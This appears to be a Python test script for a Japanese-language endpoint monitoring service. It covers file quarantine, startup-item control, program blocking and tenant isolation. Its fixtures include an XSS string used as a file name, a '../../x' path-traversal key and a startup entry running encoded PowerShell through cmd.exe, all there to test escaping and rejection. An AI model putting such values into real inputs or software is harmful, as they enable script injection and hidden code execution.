check('id="stored"' in html and f'action="{PC}/vault/ask"' in html and not [w for w in JARGON if w in visible(html)],
      "the PC's page has a place for files put away, in plain words")
r = vpost(A, f"{PC}/vault/ask", PC, "setup_free.exe")
check(r.status_code == 303 and "C:\\ から始まる形" in pc_text(A), "a name without its place is asked for again")
r = vpost(A, f"{PC}/vault/ask", PC, EVIL)
check(r.status_code == 200 and "setup_free.exe」を、隔離しますか" in r.text and "元に戻せます" in r.text and f'action="{PC}/vault"' in r.text
      and not [w for w in JARGON if w in r.text],
      "before the command there is a page that says which file and what follows")
with SessionLocal() as s:
    check(s.query(Stored).count() == 0 and s.query(Command).filter(Command.kind == "vault").count() == 0, "...and asking alone does nothing")
r = vpost(A, f"{PC}/vault", PC, EVIL)
check(r.headers["location"] == f"{PC}/apps#stored", "the command is queued")
page = pc_text(A)
check("隔離する指示を出しました" in page and "パソコンにまだ届いていません" in page and "setup_free.exe" in page, "the file is listed as on its way")
r = vpost(A, f"{PC}/vault", PC, EVIL)
with SessionLocal() as s:
    check(s.query(Stored).count() == 1 and "すでに隔離してあるか" in pc_text(A), "the same file is not asked for twice")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["kind"] == "vault" and cmds[0]["args"] == "put " + EVIL, "the PC gets the place whole, braces and all")
with SessionLocal() as s:
    SID = s.query(Stored).one().id
r = post(A, f"{PC}/vault/{SID}/back", PC)
check("いまは操作できません" in pc_text(A), "a file that is not put away yet cannot be put back")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH,
            json={"state": "done", "result": "vault: put 0123456789abcdef " + "cd" * 32 + " 4096 stopped=1"})
page = pc_text(A)
check("隔離してあります" in page and "cd" * 32 in page and "動いていたアプリ 1 つを止めました" in page
      and f'action="{PC}/vault/{SID}/back"' in page and f'action="{PC}/vault/{SID}/drop"' in page,
      "the PC's answer: the file is put away, with its fingerprint, and can be put back or deleted")
check(B.post(f"{PC}/vault/{SID}/back", data={"csrf": csrf(B, "/pcs")}, follow_redirects=False).status_code == 303
      and vpost(B, f"{PC}/vault", "/pcs", EVIL).status_code == 303
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [],
      "tenant isolation: B can neither put a file of A's PC away nor back")
r = post(A, f"{PC}/vault/{SID}/drop", PC)
check("チェックを入れてから" in pc_text(A) and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [],
      "deleting for good needs its tick")
# put back: the PC cannot (something is there), then can
post(A, f"{PC}/vault/{SID}/back", PC)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["args"] == "back 0123456789abcdef", "put back is asked for by the PC's name for the file")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "failed", "result": "vault: something is at its place"})
page = pc_text(A)
check("元の場所に、別のファイルがあります" in page and "隔離してあります" in page and f'action="{PC}/vault/{SID}/back"' in page,
      "the PC could not put it back: the page says why, and the file is still put away")
post(A, f"{PC}/vault/{SID}/back", PC)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "vault: back 0123456789abcdef"})
page = pc_text(A)
check("元に戻しました" in page and f'action="{PC}/vault/{SID}/back"' not in page, "put back: nothing more to do with it")
# put away again, then deleted for good
vpost(A, f"{PC}/vault", PC, EVIL)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH,
            json={"state": "done", "result": "vault: put fedcba9876543210 " + "cd" * 32 + " 4096 stopped=0"})
with SessionLocal() as s:
    SID2 = s.query(Stored).order_by(Stored.id.desc()).first().id
r = A.post(f"{PC}/vault/{SID2}/drop", data={"csrf": csrf(A, PC), "sure": "1"}, follow_redirects=False)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(SID2 != SID and len(cmds) == 1 and cmds[0]["args"] == "drop fedcba9876543210", "a file put back can be put away again; deleting is asked for by name")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "vault: dropped fedcba9876543210"})
check("消しました" in pc_text(A), "deleted for good")
# a PC that refuses
vpost(A, f"{PC}/vault", PC, "C:\\Users\\suzuki\\Documents\\letter.exe")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "failed", "result": "vault: not a file that runs"})
page = pc_text(A)
check("隔離できませんでした" in page and "アプリやスクリプトではないので" in page and "vault: not a file" not in shown(page),
      "the PC refused: the page says why in plain words")
# from a notice and from a line of a PC's record
agent.post("/api/v1/alerts", headers=AUTH, json={"alerts": [alert("susp_dl", "Suspicious download", "high", Image=EVIL,
                                                                    CommandLine="setup_free.exe /S", ParentImage="C:\\Windows\\explorer.exe")]})
with SessionLocal() as s:
    evil_alert = s.query(Alert).filter(Alert.rule_id == "susp_dl").one().id
html = A.get(f"/alerts/{evil_alert}").text
check(f'action="{PC}/vault/ask"' in html and "「setup_free.exe」を隔離する" in html and "explorer.exe」を隔離する" not in html,
      "an お知らせ offers to put away the file it names, and not Windows' own")
r = A.post(f"{PC}/vault/ask", data={"csrf": csrf(A, f"/alerts/{evil_alert}"), "path": EVIL, "alert": str(evil_alert)})
check(f'name="alert" value="{evil_alert}"' in r.text and f'href="/alerts/{evil_alert}"' in r.text, "...and the page in between leads back to it")
db_set(Alert, [Alert.id == evil_alert], status="resolved", resolution="benign", resolved_at=utcnow())

# --- Startup items: what starts by itself on a PC, listed when asked, switched off and on (the agent's autoruns.c) ---
from app import autoruns as ar  # noqa: E402
from app.models import StartList  # noqa: E402

AUTO = f"{PC}/autoruns"
ITEMS = [
    {"i": "aaaaaaaaaaaaaaa1", "k": "run", "w": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "n": "FreeUpdater", "l": "",
     "c": "\"C:\\Users\\suzuki\\AppData\\Roaming\\upd\\upd.exe\" /quiet", "p": "C:\\Users\\suzuki\\AppData\\Roaming\\upd\\upd.exe",
     "u": "", "o": "", "g": 1, "m": 0, "e": 1, "x": 1},
    {"i": "aaaaaaaaaaaaaaa2", "k": "service", "w": "", "n": "AcmeBackup", "l": "Acme Backup Service", "c": "C:\\Program Files\\Acme\\bk.exe",
     "p": "C:\\Program Files\\Acme\\bk.exe", "u": "", "o": "Acme Software K.K.", "g": 2, "m": 0, "e": 1, "x": 1},
    {"i": "aaaaaaaaaaaaaaa3", "k": "run", "w": "HKLM\\...\\Run", "n": "sheepdog-tray", "l": "", "c": "\"C:\\Program Files\\sheepdog\\sheepdogw.exe\" tray",
     "p": "C:\\Program Files\\sheepdog\\sheepdogw.exe", "u": "", "o": "PAPS, N.P.O.", "g": 2, "m": 0, "e": 1, "x": 0},
    {"i": "aaaaaaaaaaaaaaa4", "k": "startup", "w": "C:\\Users\\suzuki\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
     "n": "<script>alert(1)</script>.lnk", "l": "", "c": "C:\\x\\y.exe", "p": "C:\\x\\y.exe", "u": "suzuki", "o": "", "g": 3, "m": 0, "e": 0, "x": 1},
    {"i": "aaaaaaaaaaaaaaa7", "k": "service", "w": "", "n": "UpdSvc", "l": "", "c": "C:\\Windows\\System32\\cmd.exe /c powershell -enc AAAA",
     "p": "C:\\Windows\\System32\\cmd.exe", "u": "", "o": "Microsoft Corporation", "g": 2, "m": 2, "e": 1, "x": 1},
    {"i": "aaaaaaaaaaaaaaa8", "k": "task", "w": "\\", "n": "SoftLanding", "l": "", "c": "(not a program)", "p": "", "u": "", "o": "", "g": 0, "m": 0, "e": 1, "x": 1},
    {"i": "aaaaaaaaaaaaaaa9", "k": "service", "w": "", "n": "WinDefend", "l": "Microsoft Defender Antivirus Service", "c": "\"C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe\"",
     "p": "C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe", "u": "", "o": "Microsoft Corporation", "g": 2, "m": 2, "e": 1, "x": 0},
    {"i": "not-an-id", "k": "run", "n": "x"}, {"i": "aaaaaaaaaaaaaaa5", "k": "driver", "n": "x"}, "junk", {"i": "aaaaaaaaaaaaaaa1", "k": "run", "n": "twice"},
    {"i": "aaaaaaaaaaaaaaa6", "k": "task", "w": "\\", "n": "t" * 500, "l": 5, "c": "a\x00b\nc", "p": "", "u": "", "o": "", "g": 99, "m": -1, "e": True, "x": "1"},
]
got = ar.clean(ITEMS)
check([g["i"][-1] for g in got] == ["1", "2", "3", "4", "7", "8", "9", "6"] and len(got[7]["n"]) == 200 and got[7]["l"] == "" and got[7]["c"] == "a b c"
      and (got[7]["g"], got[7]["m"], got[7]["e"], got[7]["x"]) == (0, 0, 0, 0),
      "a PC's list is cleaned: known kinds, ids of the right form, each once, fields of their type and size")
check(ar.switched("autoruns: off aaaaaaaaaaaaaaa1") == ("off", "aaaaaaaaaaaaaaa1") and ar.switched("autoruns: off x") is None
      and ar.switched("autoruns: off aaaaaaaaaaaaaaa1 and more") is None, "the PC's answer to a switch is read strictly")

html = pc_text(A)
check(f'href="{AUTO}"' in html, "the PC's page leads to what starts by itself")
html = A.get(AUTO).text
check("まだ一覧を取り寄せていません" in html and f'action="{AUTO}"' in html and not [w for w in JARGON if w in visible(html)],
      "nothing is there until somebody asks, in plain words")
check(B.get(AUTO, follow_redirects=False).headers.get("location") == "/pcs" and post(B, AUTO, "/pcs").headers.get("location") == "/pcs"
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "tenant isolation: B cannot ask A's PC")
r = post(A, AUTO, AUTO)
html = A.get(AUTO).text
check(r.headers["location"] == AUTO and "パソコンに聞いています" in html and 'http-equiv="refresh"' in html, "asking: the page waits for the PC")
post(A, AUTO, AUTO)
with SessionLocal() as s:
    check(s.query(Command).filter(Command.kind == "autoruns").count() == 1 and "すでに取り寄せています" in A.get(AUTO).text, "the list is not asked for twice at once")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["kind"] == "autoruns" and cmds[0]["args"] == "list", "the PC is asked for its list")
LISTCMD = cmds[0]["id"]
r = agent.post(f"/api/v1/commands/{LISTCMD}/data", headers=AUTH, json={"scanned": 9, "matched": 9, "events": ITEMS})
check(r.status_code == 200 and r.json()["stored"] == 8, "the list comes as the data of that command")
check(agent.post(f"/api/v1/commands/{LISTCMD}/data", headers=AUTH, json={"events": []}).status_code == 409, "...once")
agent.patch(f"/api/v1/commands/{LISTCMD}", headers=AUTH, json={"state": "done", "result": "autoruns: sent 8"})
html = A.get(AUTO).text
check("FreeUpdater" in html and "Acme Backup Service" in html and "作った会社の署名がありません" in html and "Acme Software K.K." in html
      and "upd.exe" in html and 'http-equiv="refresh"' not in html and "8 件" in html, "the list is shown: name, program, who made it")
check("Windows の道具を使って、別のものを起動します" in html and "powershell -enc AAAA" in html and "アプリではなく、Windows の部品を呼び出します" in html
      and "(not a program)" not in html and f'{AUTO}/aaaaaaaaaaaaaaa9/' not in html and html.count("外せません") >= 3,
      "an entry that starts through one of Windows' launchers stands out; Microsoft Defender's has no button")
check("<script>alert(1)" not in html and "&lt;script&gt;alert(1)&lt;/script&gt;" in html and "suzuki さんだけ" in html and "外してあります" in html,
      "a name from the PC is shown as text; whose entry it is, and that it is off")
check(f'action="{AUTO}/aaaaaaaaaaaaaaa1/off"' in html and f'action="{AUTO}/aaaaaaaaaaaaaaa4/on"' in html
      and f'{AUTO}/aaaaaaaaaaaaaaa3/' not in html and "sheepdog (この見守りソフト自身)" in html,
      "an entry that is on can be taken out, one that is off put back, and sheepdog's own neither")
check(not [w for w in JARGON if w in visible(html)], "the list is in plain words")
check(post(A, f"{AUTO}/aaaaaaaaaaaaaaa3/off", AUTO).status_code == 303 and post(A, f"{AUTO}/aaaaaaaaaaaaaaa9/off", AUTO).status_code == 303
      and post(A, f"{AUTO}/aaaaaaaaaaaaaaa1/delete", AUTO).status_code == 303
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [],
      "sheepdog's own entry, an unknown entry, an unknown word: no command")
post(A, f"{AUTO}/aaaaaaaaaaaaaaa1/off", AUTO)
html = A.get(AUTO).text
check("外す指示を出しました" in html and f'action="{AUTO}/aaaaaaaaaaaaaaa1/off"' not in html, "taking one out: on its way, and not to be asked twice")
post(A, f"{AUTO}/aaaaaaaaaaaaaaa1/on", AUTO)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["args"] == "off aaaaaaaaaaaaaaa1", "the PC gets the entry's id; a second command for the same entry is not queued")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "autoruns: off aaaaaaaaaaaaaaa1"})
html = A.get(AUTO).text
check(f'action="{AUTO}/aaaaaaaaaaaaaaa1/on"' in html and html.count("外してあります") == 3, "the PC did it: the list shows the entry as out, and it can be put back")
post(A, f"{AUTO}/aaaaaaaaaaaaaaa2/off", AUTO)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "failed", "result": "autoruns: could not be switched (err=0x5)"})
html = A.get(AUTO).text
check("パソコンの側で切り替えられませんでした" in html and f'action="{AUTO}/aaaaaaaaaaaaaaa2/off"' in html, "the PC could not: the page says so, and the entry is as it was")
pcpage = pc_text(A)
check("自動で起動するものの一覧・外す・戻す" in pcpage and "パソコンの側で切り替えられませんでした" in pcpage and "autoruns:" not in shown(pcpage),
      "the PC's page names these commands, and why one did not work, in plain words")
# a new list takes the place of the old one
post(A, AUTO, AUTO)
html = A.get(AUTO).text
check("パソコンに聞いています" in html and "FreeUpdater" in html, "asking again: the list that is there stays until the new one comes")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.post(f"/api/v1/commands/{cmds[0]['id']}/data", headers=AUTH, json={"events": ITEMS[1:2]})
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "autoruns: sent 1"})
html = A.get(AUTO).text
check("FreeUpdater" not in html and "Acme Backup Service" in html and "1 件" in html, "the new list takes its place")
post(A, AUTO, AUTO)
with SessionLocal() as s:
    check(s.query(StartList).count() == 2, "of a PC's lists, only the newest that came and the one asked for are kept")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "failed", "result": "unknown kind"})
html = A.get(AUTO).text
check("古い版で、この操作ができません" in html and "Acme Backup Service" in html and 'http-equiv="refresh"' not in html,
      "an older agent says it cannot: the page says so and stops waiting")

# --- Running apps: the programs that run on a PC, listed when asked; not letting one start (the agent's apps.c, stops.c) ---
from app import apps as ap  # noqa: E402
from app.models import AppList  # noqa: E402

APPS = f"{PC}/apps"
NOW_S = int(time.time())
UPD = "C:\\Users\\suzuki\\AppData\\Roaming\\upd\\upd.exe"
ROWS = [
    {"s": 1, "k": 0, "c": 2, "t": NOW_S - 600, "f": NOW_S - 3600, "b": 0, "x": 0, "p": UPD, "n": "Free Updater", "o": ""},
    {"s": 2, "k": 0, "c": 1, "t": NOW_S - 9000, "f": NOW_S - 90 * 86400, "b": 1, "x": 0, "p": "C:\\Program Files\\Acme\\bk.exe", "n": "Acme Backup", "o": "Acme Software K.K."},
    {"s": 2, "k": 2, "c": 5, "t": NOW_S - 9000, "f": NOW_S - 90 * 86400, "b": 1, "x": 1, "p": "C:\\Windows\\System32\\svchost.exe", "n": "Host Process", "o": "Microsoft Windows"},
    {"s": 2, "k": 0, "c": 1, "t": NOW_S - 50, "f": NOW_S - 90 * 86400, "b": 1, "x": 1, "p": "C:\\Program Files\\sheepdog\\sheepdog.exe", "n": "sheepdog", "o": "PAPS, N.P.O."},
    {"s": 3, "k": 0, "c": 0, "t": 0, "f": NOW_S - 86400, "b": 0, "x": 0, "p": "C:\\x\\<script>alert(1)</script>.exe", "n": "", "o": ""},
    {"s": 2, "k": 0, "c": 1, "t": 0, "f": 0, "b": 1, "x": 0, "p": "C:\\" + "d" * 300 + "\\long.exe", "n": "Long", "o": "Far Away Inc."},
    {"p": "relative.exe"}, "junk", {"s": 9, "k": -1, "c": "3", "t": True, "f": None, "b": 7, "x": "1", "p": "C:\\ok\\odd.exe", "n": 5, "o": "a\x00b"},
    {"p": UPD.upper(), "n": "twice"},
]
rows, stops = ap.clean(ROWS + [{"stops": [{"i": "bbbbbbbbbbbbbbb1", "p": "C:\\old\\game.exe", "a": NOW_S - 86400, "n": 3, "l": NOW_S - 60},
                                         {"i": "nope", "p": "C:\\x.exe"}, {"i": "bbbbbbbbbbbbbbb2", "p": "x.exe"}, 5]}])
check([ap.key_of(r["p"]) == ap.key_of(r["p"].upper()) for r in rows] == [True] * 7 and len(rows) == 7
      and (rows[6]["s"], rows[6]["k"], rows[6]["c"], rows[6]["t"], rows[6]["b"], rows[6]["x"], rows[6]["n"], rows[6]["o"]) == (0, 0, 0, 0, 0, 0, "", "a b")
      and [s["i"] for s in stops] == ["bbbbbbbbbbbbbbb1"],
      "a PC's list of programs is cleaned: places on a drive, each once, fields of their type and size; so is the contact's list")
check(ap.note("stops: on bbbbbbbbbbbbbbb1 stopped=2") == "起動させないようにしました (動いていた 2 個を止めました)。"
      and ap.note("stops: on bbbbbbbbbbbbbbb1 stopped=2 x").startswith("パソコンからの答え") and "Windows の一部" in ap.note("stops: part of Windows"),
      "the PC's answers are read strictly, and said in plain words")
html = A.get(APPS).text
check("まだ一覧を取り寄せていません" in html and f'action="{APPS}"' in html and not [w for w in JARGON if w in visible(html)],
      "programs: nothing is there until somebody asks, in plain words")
check(f'href="{APPS}"' in pc_text(A), "the PC's page leads to it")
check(B.get(APPS, follow_redirects=False).headers.get("location") == "/pcs" and post(B, APPS, "/pcs").headers.get("location") == "/pcs"
      and post(B, APPS + "/stop", "/pcs", key=ap.key_of(UPD)).headers.get("location") == "/pcs"
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "tenant isolation: B cannot ask A's PC, nor stop a program on it")
r = post(A, APPS, APPS)
html = A.get(APPS).text
check(r.headers["location"] == APPS and "パソコンに聞いています" in html and 'http-equiv="refresh"' in html, "asking: the page waits for the PC")
post(A, APPS, APPS)
with SessionLocal() as s:
    check(s.query(Command).filter(Command.kind == "apps").count() == 1 and "すでに取り寄せています" in A.get(APPS).text, "the list is not asked for twice at once")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["kind"] == "apps" and cmds[0]["args"] == "list", "the PC is asked for its list")
r = agent.post(f"/api/v1/commands/{cmds[0]['id']}/data", headers=AUTH, json={"scanned": 7, "matched": 7, "events": ROWS + [{"stops": []}]})
check(r.status_code == 200 and r.json()["stored"] == 7, "the list comes as the data of that command")
check(agent.post(f"/api/v1/commands/{cmds[0]['id']}/data", headers=AUTH, json={"events": []}).status_code == 409, "...once")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "apps: sent 7"})
def apps_tab(c, f=""):
    """One list of the page of the programs: what deserves a look (""), main, stops, win, fresh, unk, named."""
    return c.get(APPS + (f"?f={f}" if f else "")).text
def apps_all(c):
    return "".join(apps_tab(c, f) for f in ("", "main", "stops", "win", "fresh", "unk", "named"))
def tab_n(html, word):
    m = re.search(word + r'<span class="c[^"]*">(\d+)</span>', html)
    return int(m.group(1)) if m else -1
html, main, unk = A.get(APPS).text, apps_tab(A, "main"), apps_tab(A, "unk")
K_UPD, K_BK, K_SVC, K_LONG = ap.key_of(UPD), ap.key_of(ROWS[1]["p"]), ap.key_of(ROWS[2]["p"]), ap.key_of(ROWS[5]["p"])
check("Free Updater" in html and "発行元が分かりません" in html and "作った会社の署名がありません" in html and "upd.exe" in html and "2 個 動いています" in html and "初めて" in html
      and "Acme Backup" not in html and tab_n(html, "確かめたいもの") == 1 and 'class="c mid">1<' in html and 'http-equiv="refresh"' not in html,
      "the page opens with what runs now and deserves a look: nobody can name who made it, or it is new")
check("Free Updater" in main and "Acme Backup" in main and "Acme Software K.K." in main and "Host Process" not in main and "alert(1)" not in main
      and tab_n(html, "動いているもの") == main.count('<details class="prog') and tab_n(html, "止めているもの") == 0,
      "the second list is all that runs now, Windows' own apart")
check("Windows の部品 (1)" in html and "Host Process" in apps_tab(A, "win") and "Free Updater" in apps_tab(A, "fresh") and "この 7 日に初めて見たもの (2)" in html
      and "発行元の分からないもの (2)" in html and "Free Updater" in unk and "Acme Backup" not in unk and "出さない起動元" not in html,
      "the lists looked at less often are a line under the list: Windows' own, what is new (running or not), what nobody can name")
check(apps_tab(A, "nonsense") .count('<details class="prog') == html.count('<details class="prog') and 'class="on" aria-current="true"><svg class="ic" aria-hidden="true"><use href="#i-unk">' in apps_tab(A, "nonsense"),
      "an address that names no list shows the first one")
check('class="info"' in html and 'class="pop small"' in html and "この画面について" not in html and "data-appq" in html and 'data-tab="check"' in html and 'data-tab="main"' in main
      and 'data-q="free updater upd.exe 発行元が分かりません' in html, "what the page is, is said behind the '?'; the box narrows the list by name, maker and place")
css_new = pathlib.Path("app/static/app.css").read_text(encoding="utf-8")
css_new = re.sub(r"\{[^}]*\}", "{}", css_new[css_new.index("/* the programs of a PC, laid out as on the PC's own page"):])
check(not re.search(r"(?:^|[},])\s*\.(info|grp|lv|st|on|off|mid|sub|tabs|kv|ic|chev|ph)\s*[{,:]", css_new),
      "the look of this list does not restyle a class other pages use by its bare name (a message's band is .flash.info, a badge .lv.info)")
check("<script>alert(1)</script>" not in unk and "&lt;script&gt;alert(1)&lt;/script&gt;.exe" in unk and "<script>alert" not in apps_all(A).replace("<script>alert(1)</script>", "", 0), "a name out of a PC is shown as text")
check(html.count(f'value="{K_UPD}"') == 1 and main.count(f'value="{K_BK}"') == 1 and f'value="{K_SVC}"' not in apps_tab(A, "win") and f'value="{K_LONG}"' not in main
      and "止められません" in main, "the button is there where the PC said it can, and where the place fits a command")
check(f'name="path" value="{UPD}"' in html and "隔離する" in html, "...and the file can be put away from the same line")
check(not [w for w in JARGON if w in visible(html)], "the list is in plain words")
r = A.post(APPS + "/stop/ask", data={"csrf": csrf(A, APPS), "key": K_UPD}, follow_redirects=False)
check(r.status_code == 200 and "起動させないようにしますか" in r.text and UPD in r.text and "いま動いている 2 個を止めます" in r.text
      and "保存していない内容は失われます" in r.text and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [],
      "stopping a program: first the page that says which one and what follows")
check(post(A, APPS + "/stop", APPS, key=K_SVC).headers["location"] == APPS and post(A, APPS + "/stop", APPS, key=K_LONG).headers["location"] == APPS
      and post(A, APPS + "/stop", APPS, key="../../x").headers["location"] == APPS
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "what the PC will not stop, and what is not in the list, is not asked for")
post(A, APPS + "/stop", APPS, key=K_UPD)
post(A, APPS + "/stop", APPS, key=K_UPD)
html = A.get(APPS).text
check("起動させない指示を出しました" in html and html.count(f'value="{K_UPD}"') == 0 and "すでに指示を出しています" in html, "asked once; the line says it is on its way")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["kind"] == "apps" and cmds[0]["args"] == "stop " + UPD, "the PC is told the place")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "stops: on cccccccccccccc01 stopped=2"})
html = A.get(APPS).text
check(tab_n(html, "止めているもの") == 1 and tab_n(html, "確かめたいもの") == 0 and "Free Updater" not in html and "確かめたいものはありません" in html
      and f'action="{APPS}/unstop/cccccccccccccc01"' in apps_tab(A, "stops") and "upd.exe" in apps_tab(A, "stops")
      and "起動させないようにしています" in apps_tab(A, "unk") and "止めています" in apps_tab(A, "unk") and "2 個 動いています" not in apps_all(A)
      and apps_all(A).count(f'value="{K_UPD}"') == 0,
      "the PC did it: the page says so without a new list - it runs no more, so it is among what is stopped, not among what to look at")
pcpage = pc_text(A)
check("実行中のアプリの一覧・起動させない・解除" in pcpage and "stops:" not in shown(pcpage), "the PC's page lists the steps in plain words")
check(post(A, APPS + "/unstop/cccccccccccccc09", APPS).headers["location"] == APPS + "?f=stops"
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "only an entry that is there is taken off")
post(A, APPS + "/unstop/cccccccccccccc01", APPS)
check('<span class="st wait">解除の指示を出しました</span>' in apps_tab(A, "stops"), "taking it off: on its way, said in the list it was pressed in")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["args"] == "unstop cccccccccccccc01", "the PC is told which entry")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "stops: off cccccccccccccc01"})
html = A.get(APPS).text
check(tab_n(html, "止めているもの") == 0 and "担当者が起動させないようにしているものはありません" in apps_tab(A, "stops") and apps_tab(A, "unk").count(f'value="{K_UPD}"') == 1, "taken off: the button is back")
post(A, APPS + "/stop", APPS, key=K_BK)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "failed", "result": "stops: part of Windows"})
html = apps_tab(A, "main")
check("Windows の一部なので、止められません" in html and html.count(f'value="{K_BK}"') == 1, "the PC refused: the line says why, and nothing changed")
post(A, APPS, APPS)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.post(f"/api/v1/commands/{cmds[0]['id']}/data", headers=AUTH, json={"events": ROWS[1:2] + [{"stops": [{"i": "cccccccccccccc02", "p": ROWS[1]["p"], "a": NOW_S - 30, "n": 4, "l": NOW_S - 5}]}]})
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "apps: sent 1"})
html = apps_all(A)
with SessionLocal() as s:
    check("Free Updater" not in html and "4 回" in html and f'action="{APPS}/unstop/cccccccccccccc02"' in html and s.query(AppList).count() == 2,
          "a new list takes the place of the old one, with the PC's own count of what it stopped")
post(A, APPS, APPS)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "failed", "result": "unknown kind"})
html = apps_tab(A, "main")
check("古い版で、この操作ができません" in html and "Acme Backup" in html and 'http-equiv="refresh"' not in html,
      "an older agent says it cannot: the page says so and stops waiting")

# --- Running apps, live: while a page of the PC is open it asks for the newest list every few seconds ---
import datetime as _dt
def live(c, have=0, view="full", token=None, tab="main"):
    return c.post(APPS + "/live", data={"csrf": csrf(c, APPS) if token is None else token, "view": view, "have": str(have), "tab": tab})
def age_last_list(seconds):
    """Make the newest question about the programs look this much older."""
    with SessionLocal() as s:
        row = s.query(AppList).filter(AppList.agent_id == int(PC.rsplit("/", 1)[1])).order_by(AppList.id.desc()).first()
        row.created_at = row.created_at - _dt.timedelta(seconds=seconds)
        cmd = s.get(Command, row.command_id)
        cmd.created_at = cmd.created_at - _dt.timedelta(seconds=seconds)
        s.commit()
def list_commands():
    with SessionLocal() as s:
        return [(c.id, c.state) for c in s.query(Command).filter(Command.kind == "apps", Command.args == "list").order_by(Command.id)]
html = A.get(APPS).text
check(f'data-live="{APPS}/live"' in html and 'data-view="full"' in html and "ライブ表示を続ける" in html
      and f'data-live="{PC}/view/live"' in A.get(PC).text and 'data-view="home"' in A.get(PC).text,
      "the page of the programs and the PC's first page both carry what is live")
check(live(A, token="nope").status_code == 403
      and B.post(APPS + "/live", data={"csrf": csrf(B, "/pcs")}).status_code == 404, "live: not without the page's token, and not another organization's PC")
r = live(A)
check(r.status_code == 200 and r.json()["state"] == "failed" and "古い版" in r.json()["note"] and "Acme Backup" in r.json()["html"]
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "live: after a PC said it cannot, it is not asked again at once")
age_last_list(301)
r = live(A)
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["kind"] == "apps" and cmds[0]["args"] == "list", "...but five minutes later it is (it may have a newer version by then)")
check(live(A).json()["state"] == "live" and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "live: one question at a time")
agent.post(f"/api/v1/commands/{cmds[0]['id']}/data", headers=AUTH, json={"events": ROWS[:2] + [{"stops": []}]})
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "apps: sent 2"})
j = live(A).json()
check(j["state"] == "live" and j["id"] and "Free Updater" in j["html"] and f'action="{APPS}/stop/ask"' in j["html"] and j["at"] > 0
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "live: the new list comes as a piece of the page; a fresh list is not asked for again")
check("html" not in live(A, have=j["id"]).json(), "...and not a second time to a page that has it")
age_last_list(15)
live(A, have=j["id"])
check(list_commands()[-1][1] == "pending" and len(list_commands()) <= 3, "live: after 15 seconds the PC is asked again, and the questions that are over do not pile up")
age_last_list(601)
check(agent.get("/api/v1/commands/pending", headers=AUTH).json() == [] and list_commands()[-1][1] == "canceled",
      "a question nobody fetched for ten minutes is not handed to the PC: with no page open, nothing is sent")
check("古い版" not in A.get(APPS).text and "答えが届きませんでした" not in A.get(APPS).text, "...and the page does not call that a failure")
live(A, have=j["id"])
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
check(len(cmds) == 1 and cmds[0]["args"] == "list", "the next look at the page asks anew")
